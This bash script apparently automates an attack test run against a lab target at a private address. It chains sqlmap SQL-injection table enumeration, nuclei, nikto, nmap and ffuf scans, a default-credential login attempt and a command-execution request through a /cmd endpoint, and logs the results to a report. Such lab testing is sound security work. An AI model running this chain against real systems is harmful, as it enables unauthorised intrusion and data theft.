#!/bin/bash
# Watermark: Living_Sin (intricos777-dot) + AI agents (Hermes, Lia, opencode) - collaborative work
# Copyright (c) 2026 Living Sin (intricos777-dot) + AI agents (Hermes, Lia, opencode) - collaborative work
# Licensed under Living Sin Proprietary License (LSPL-1.0)
# See LICENSE file for details.
set -euo pipefail
TARGET="172.20.0.2"
REPORT="/workspace/report.txt"
mkdir -p /workspace

echo "=== Kali Zen Suite Exploit Test Run ===" > "$REPORT"
echo "Target: $TARGET" >> "$REPORT"
echo "Date: $(date -u)" >> "$REPORT"
echo "" >> "$REPORT"

echo "[*] Waiting for target..."
for i in $(seq 1 60); do
  if curl -s --max-time 1 "http://$TARGET:8080/" >/dev/null 2>&1; then echo "up"; break; fi
  sleep 2
done

echo "[1] SQLi enumeration" >> "$REPORT"
sqlmap -u "http://$TARGET:8080/search?q=*" --batch --level=3 --risk=3 --tables >> "$REPORT" 2>&1 || true

echo "[2] Nuclei scan" >> "$REPORT"
nuclei -u "http://$TARGET:8080" -t technologies/ -severity low >> "$REPORT" 2>&1 || true

echo "[3] Nikto scan" >> "$REPORT"
nikto -h "http://$TARGET:8080" >> "$REPORT" 2>&1 || true

echo "[4] Nmap service detection" >> "$REPORT"
nmap -sV -p- "$TARGET" >> "$REPORT" 2>&1 || true

echo "[5] FFUF dir fuzz" >> "$REPORT"
ffuf -u "http://$TARGET:8080/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403 >> "$REPORT" 2>&1 || true

echo "[6] Credential test /login" >> "$REPORT"
curl -s -X POST "http://$TARGET:8080/login" -d "user=admin&pass=admin123" >> "$REPORT" 2>&1 || true

echo "[7] RCE via /cmd" >> "$REPORT"
curl -s "http://$TARGET:8080/cmd?c=id" >> "$REPORT" 2>&1 || true

echo "=== End ===" >> "$REPORT"
echo "[*] Report written to $REPORT"
